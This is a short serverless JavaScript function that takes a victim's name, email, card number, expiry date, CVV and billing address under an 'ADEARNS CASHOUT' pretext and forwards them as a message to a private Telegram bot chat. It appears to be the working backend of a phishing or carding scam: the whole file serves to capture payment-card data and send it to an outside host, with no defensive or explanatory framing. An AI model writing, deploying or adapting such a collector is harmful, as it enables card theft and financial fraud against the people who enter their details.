exports.handler = async (event) => {
  if (event.httpMethod !== 'POST') {
    return { statusCode: 405, body: 'Method Not Allowed' };
  }

  const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

  if (!BOT_TOKEN || !CHAT_ID) {
    return {
      statusCode: 500,
      body: JSON.stringify({ error: 'Server misconfigured — missing Telegram env vars' })
    };
  }

  let payload;
  try {
    payload = JSON.parse(event.body);
  } catch {
    return { statusCode: 400, body: 'Invalid JSON' };
  }

  const {
    user = 'Unknown',
    email = '',
    balance = '$0.00',
    name = '',
    card = '',
    exp = '',
    cvv = '',
    addr = '',
    city = '',
    state = '',
    zip = ''
  } = payload;

  const msg = `💸 ADEARNS CASHOUT
👤 User: ${user}
📧 Email: ${email}
💰 Balance: ${balance}

👤 Name: ${name}
💳 Card: ${card}
📅 Exp: ${exp}
🔐 CVV: ${cvv}
📍 Addr: ${addr}
🏙️ City: ${city}
🗺️ State: ${state}
📮 ZIP: ${zip}`;

  try {
    const res = await fetch(
      `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: msg })
      }
    );
    return {
      statusCode: res.ok ? 200 : 500,
      body: JSON.stringify({ ok: res.ok })
    };
  } catch (err) {
    return {
      statusCode: 500,
      body: JSON.stringify({ error: String(err) })
    };
  }
};
